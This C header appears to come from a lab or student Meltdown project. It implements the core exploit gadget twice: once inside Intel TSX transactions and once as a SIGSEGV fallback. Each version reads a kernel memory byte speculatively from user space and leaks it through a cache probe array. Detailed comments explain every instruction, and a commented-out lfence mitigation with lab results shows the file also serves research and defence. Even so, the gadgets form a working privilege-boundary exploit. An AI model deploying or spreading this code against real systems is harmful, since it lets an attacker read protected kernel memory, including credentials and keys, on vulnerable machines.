/*
 * tsx.h - Intel TSX (Transactional Synchronization Extensions) Support
 *
 * CK (march 11): this file contains the actual attack. flush_reload.c was
 * the observation machinery. THIS is where the privilege boundary gets crossed.
 *
 * to understand why this file exists, you need to understand the problem
 * we are solving. the attack needs to read a kernel memory address from
 * user space. the moment we try, the CPU raises a fault. architecturally
 * nothing happened. but the cache fingerprint is there. the question is:
 * how do we survive the fault without crashing, and how do we do it fast?
 *
 * two approaches, both implemented here:
 *
 * APPROACH 1 - SIGSEGV signal handler (meltdown_transient_signal):
 *   let the fault fire as a SIGSEGV signal. catch it with a signal handler
 *   that calls siglongjmp to jump back past the faulting instruction.
 *   this works but is SLOW. every byte read requires:
 *     illegal load -> kernel trap -> save registers -> deliver signal ->
 *     run handler -> siglongjmp -> restore state
 *   that is thousands of cycles per byte. maybe 10-50 KB/s throughput.
 *
 * APPROACH 2 - TSX hardware transactions (meltdown_transient_tsx):
 *   wrap the gadget in a hardware transaction using intel TSX/RTM.
 *   if anything inside the transaction faults, the CPU aborts the transaction
 *   entirely in hardware. no signal. no kernel. no context switch.
 *   execution jumps back to _xbegin() with an abort code. cost: ~10-20 cycles.
 *   this is why TSX mode hits 503 KB/s vs ~50 KB/s for signal mode.
 *
 * THE KEY INSIGHT THAT MAKES BOTH APPROACHES WORK:
 * when the fault fires (whether as SIGSEGV or TSX abort), the CPU rolls back
 * architectural state... registers, memory writes, program counter. all restored.
 * but the L3 CACHE STATE IS NOT ROLLED BACK. the probe array access that
 * happened speculatively left a cache line hot. that survives the rollback.
 * flush_reload.c reads that fingerprint. that is the complete attack.
 *
 * requires: gcc flag -mrtm for TSX instructions
 * TSX availability checked at runtime via CPUID. falls back to SIGSEGV if unavailable.
 */

#ifndef TSX_H
#define TSX_H

#include <stdint.h>
#include <immintrin.h>      // _xbegin, _xend, _XBEGIN_STARTED

// tsx_available - check if this CPU supports RTM at runtime
//
// CK (march 11): RTM = restricted transactional memory. this is the specific
// TSX feature we need. it provides the _xbegin/_xend/_xabort instructions.
//
// we check this at runtime using the CPUID instruction. CPUID is an x86
// instruction for querying CPU capabilities. you put a "leaf" number in EAX,
// execute cpuid, and the CPU fills EAX/EBX/ECX/EDX with feature information.
//
// leaf 7, sub-leaf 0 returns "structured extended feature flags".
// EBX bit 11 = RTM support. we isolate it with (ebx >> 11) & 1.
//
// the inline asm constraints explained:
//   "=a"(eax) - OUTPUT: after cpuid, write EAX register into variable eax
//   "=b"(ebx) - OUTPUT: after cpuid, write EBX register into variable ebx
//   "=c"(ecx) - OUTPUT: after cpuid, write ECX register into variable ecx
//   "=d"(edx) - OUTPUT: after cpuid, write EDX register into variable edx
//   "a"(7)    - INPUT: before cpuid, put 7 into EAX (this selects leaf 7)
//   "c"(0)    - INPUT: before cpuid, put 0 into ECX (this selects sub-leaf 0)
//
// why check at runtime and not compile time?
// some CPUs have TSX disabled via microcode update (intel security advisory
// SA-00079 and SA-00088 disabled TSX on many affected chips). the CPU might
// physically support TSX but have it turned off. compile time checks cannot
// catch this. runtime CPUID always reflects the actual current state.
//
// returns 1 if RTM available, 0 if not. caller uses SIGSEGV path if 0.
static inline int tsx_available(void)
{
    unsigned int eax, ebx, ecx, edx;
    asm volatile(
        "cpuid"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(7), "c"(0)
        :
    );
    return (ebx >> 11) & 1;     // RTM bit
}

// meltdown_transient_tsx - the gadget wrapped in a TSX hardware transaction
//
// CK (march 12): this is the core of the attack. let me build up to it
// from scratch because the assembly here needs line by line explanation.
//
// BACKGROUND: what is a hardware transaction?
// intel TSX/RTM lets you mark a region of code as a "transaction" using
// _xbegin() and _xend(). the CPU treats everything inside as atomic.
// if anything goes wrong inside (memory conflict, fault, whatever), the
// CPU ABORTS the transaction and rolls back to the _xbegin() call.
// _xbegin() then returns an abort code instead of _XBEGIN_STARTED.
// the OS sees NOTHING. no signal. no context switch. just a hardware abort.
// cost of abort: ~10-20 cycles. cost of SIGSEGV: thousands of cycles.
//
// BACKGROUND: what is speculative execution?
// modern CPUs do not execute one instruction at a time and wait for each
// to complete. they look ahead, predict what will happen, and execute
// future instructions before knowing if they should run. this is called
// speculative execution. if the prediction was wrong (or if a fault fires),
// the CPU rolls back the architectural state: registers, memory writes.
// but microarchitectural state (cache) is NOT rolled back. this is the bug.
//
// BACKGROUND: the privilege boundary
// on linux, the kernel maps itself into every process's virtual address space
// for efficiency (so syscalls don't need page table switches). but the MMU
// enforces that user-space code (ring 3) cannot read those kernel addresses.
// any such read raises a page fault. meltdown exploits the gap between when
// the CPU SPECULATIVELY reads the kernel address and when the fault FIRES.
//
// HOW THE GADGET WORKS - line by line:
//
//   _xbegin()
//     start a hardware transaction. CPU saves a checkpoint of all register
//     state. returns _XBEGIN_STARTED if we are now inside the transaction.
//     if the transaction later aborts for any reason, execution resumes
//     at _xbegin() which now returns an abort status code.
//
//   xorq %rax, %rax
//     zero out the rax register. xor of anything with itself = 0.
//     standard x86 idiom for zeroing. faster and shorter than mov $0, %rax.
//     we need rax clean because we are about to load the secret byte into AL
//     (the low byte of rax) and use all of rax as the page offset.
//
//   1: (label)
//     local label for the zero-bias retry loop. "1b" means "label 1 backward".
//     used by the jz instruction below.
//
//   movb (%[target]), %al
//     THIS IS THE ILLEGAL LOAD. load ONE BYTE from the kernel virtual address
//     stored in the target variable, put it into AL (low byte of RAX).
//     this violates the hardware privilege boundary. the MMU will fault on this.
//     BUT... the CPU does not stop and wait for the MMU check to complete.
//     it speculatively continues executing the NEXT instruction using whatever
//     value it loaded into AL. the fault is queued for processing at retirement.
//     inside a TSX transaction, when this fault reaches retirement, the
//     transaction SILENTLY ABORTS. the CPU rolls back rax. but...
//
//   shlq $12, %rax
//     shift rax left by 12 bits = multiply by 2^12 = multiply by 4096.
//     if the secret byte was 42, rax is now 42 * 4096 = 172032.
//     this converts the secret byte into a PAGE OFFSET into the probe array.
//     probe array has 256 pages each 4096 bytes apart. page[42] starts at
//     probe_array + 42*4096. this executes SPECULATIVELY using the value
//     loaded by the illegal movb before the fault fires.
//
//   jz 1b
//     the ZERO-BIAS TRICK. if rax is zero after the shift (secret byte was 0),
//     jump back to label 1 and retry the illegal load.
//     WHY? probe_array[0 * 4096] = probe_array[0] is the BASE of the array.
//     it gets touched frequently by other code and tends to have residual
//     cache noise. encoding a zero gives ambiguous results. we retry until
//     we get a non-zero value. in practice the illegal load gives the same
//     byte consistently across retries so this does not hurt accuracy.
//
//   movq (%[probe], %rax, 1), %rbx
//     THE CACHE ENCODING. load 8 bytes from address: probe_base + rax * 1.
//     since rax = secret * 4096, this accesses probe_array[secret * 4096].
//     this brings that specific cache line into L3 cache.
//     this is the FINGERPRINT. this also executes SPECULATIVELY.
//     we do not care about the value loaded into rbx. we only care that
//     accessing that address brought the cache line in.
//
//   _xend()
//     commit the transaction. THIS LINE IS NEVER REACHED IN PRACTICE.
//     the illegal movb always causes a transaction abort before we get here.
//     but _xend() must be syntactically present to pair with _xbegin().
//     the compiler needs it. it never executes.
//
// WHAT HAPPENS AFTER THE ABORT:
//   - rax is restored to 0 (pre-transaction value). rbx restored too.
//   - execution resumes after the if block (the TSX abort skips to here)
//   - but: probe_array[secret * 4096] is HOT IN L3 CACHE
//   - we call scan_probe_array_thresh() from flush_reload.c to find it
//   - the hot page index = the secret byte value
//
// WHY DOES CACHE SURVIVE THE TSX ABORT?
// TSX was designed for transactional memory in multithreaded programming.
// it rolls back architectural state to handle conflicts. but L3 cache fills
// are considered a performance side effect, not architectural state.
// TSX's conflict detection works at the L1/L2 level for coherence purposes.
// L3 fills from inside an aborted transaction are simply not undone.
// this is documented behavior referenced in the meltdown paper (gruss et al.).
//
// asm constraints:
//   [target] "r" (target) - put target in any register, refer as %[target]
//   [probe]  "r" (probe)  - put probe in any register, refer as %[probe]
//   "rax", "rbx", "memory" - CLOBBER LIST: we modify rax and rbx inside
//                             and we touch memory. compiler must not assume
//                             these registers are unchanged after this block.
static inline void meltdown_transient_tsx(uint64_t target,
                                           volatile uint8_t *probe)
{
    if (_xbegin() == _XBEGIN_STARTED) {
        // inside the hardware transaction.
        // the illegal movb will cause a silent TSX abort.
        // but shlq + movq execute speculatively before the abort fires.
        // probe_array[secret * 4096] gets loaded into L3 cache.
        // THAT CACHE LINE SURVIVES THE ABORT.
        asm volatile(
            "xorq %%rax, %%rax\n\t"             // zero rax

            "1:\n\t"                             // retry label for zero-bias trick

            "movb (%[target]), %%al\n\t"         // ILLEGAL LOAD - reads kernel byte
                                                 // speculatively into AL before fault fires

            "shlq $12, %%rax\n\t"               // secret * 4096 = page offset into probe array

            "jz 1b\n\t"                         // if secret was 0 retry - zero encoding is noisy

            "movq (%[probe], %%rax, 1), %%rbx\n\t" // CACHE ENCODING - loads probe_array[secret*4096]
                                                    // into L3. this is the fingerprint that survives abort.
            :
            : [target] "r" (target),
              [probe]  "r" (probe)
            : "rax", "rbx", "memory"
        );

        // _xend() syntactically required to pair with _xbegin().
        // never actually reached - illegal movb always aborts before this.
        _xend();
    }
    // whether we aborted (always) or committed (never), we land here.
    // probe array cache state is set. call scan_probe_array_thresh() to read it.
}

// meltdown_transient_signal - the gadget using SIGSEGV for fault handling
//
// CK (march 12): this is the fallback path when TSX is not available.
// the assembly gadget is IDENTICAL to the TSX version above - same five
// instructions, same zero-bias trick, same cache encoding logic.
//
// the difference is entirely in HOW THE FAULT IS HANDLED:
//
// TSX path:    fault -> silent hardware abort -> ~10-20 cycles -> done
// SIGNAL path: fault -> SIGSEGV raised -> kernel trap -> save all registers ->
//              deliver signal to process -> run our signal handler ->
//              handler calls siglongjmp -> restore state -> back to caller
//              total cost: THOUSANDS of cycles per byte
//
// for this path to work, the caller (read_byte_signal in meltdown.c) MUST:
//   1. call sigsetjmp before calling this function
//   2. have installed a SIGSEGV handler that calls siglongjmp
// if neither of those is done before calling this, the SIGSEGV kills the process.
//
// the gadget itself does not know or care which fault handling path is used.
// it just runs the same 5 instructions and leaves the same cache fingerprint.
// the difference is purely in the overhead of surviving the fault.
//
// ==========================================================================
// CK (march 16): PROPOSED IMPROVEMENT - lfence insertion point
// ==========================================================================
// the speculation window that makes this attack possible exists because the
// CPU executes the shlq and movq instructions BEFORE the fault from movb fires.
// that window is typically tens to hundreds of cycles wide.
//
// inserting a single lfence instruction between movb and shlq collapses it:
//   lfence = load fence. NOTHING AFTER LFENCE EXECUTES UNTIL ALL LOADS
//   BEFORE IT HAVE FULLY RETIRED. retired = fault processed = speculation over.
//   so shlq and movq can NEVER execute speculatively after lfence.
//   no speculative execution = no cache encoding = attack fails.
//
// we proved this experimentally on the lab machine:
//   without lfence: 128/128 bytes, 0.00% error, 1.1 KB/s  (attack works)
//   with lfence:    9/128 bytes, 92.97% error, 0.0 KB/s   (attack broken)
//
// proposed endterm work: build a static analysis tool that detects this
// exact pattern (load -> dependent memory access) in C source or LLVM IR
// and automatically inserts lfence after the flagged load. zero runtime
// overhead on code that does not contain this gadget pattern.
//
// patched version of the gadget (NOT compiled - shown for reference only):
//
// #ifdef PROPOSED_LFENCE_MITIGATION
// static inline void meltdown_transient_signal_hardened(uint64_t target,
//                                                        volatile uint8_t *probe)
// {
//     asm volatile(
//         "xorq %%rax, %%rax\n\t"
//         "1:\n\t"
//         "movb (%[target]), %%al\n\t"            // illegal load
//         "lfence\n\t"                            // INSERTED BY STATIC ANALYZER
//                                                 // SPECULATION WINDOW CLOSED HERE
//                                                 // nothing after this runs speculatively
//         "shlq $12, %%rax\n\t"                  // never executes speculatively
//         "jz 1b\n\t"
//         "movq (%[probe], %%rax, 1), %%rbx\n\t" // never encodes into cache
//         :
//         : [target] "r" (target), [probe] "r" (probe)
//         : "rax", "rbx", "memory"
//     );
// }
// #endif
// ==========================================================================
static inline void meltdown_transient_signal(uint64_t target,
                                              volatile uint8_t *probe)
{
    asm volatile(
        "xorq %%rax, %%rax\n\t"
        "1:\n\t"
        "movb (%[target]), %%al\n\t"            // illegal kernel load
        "shlq $12, %%rax\n\t"                  // secret * 4096
        "jz 1b\n\t"                            // zero-bias retry
        "movq (%[probe], %%rax, 1), %%rbx\n\t" // encode secret into cache
        :
        : [target] "r" (target),
          [probe]  "r" (probe)
        : "rax", "rbx", "memory"
    );
}

#endif // TSX_H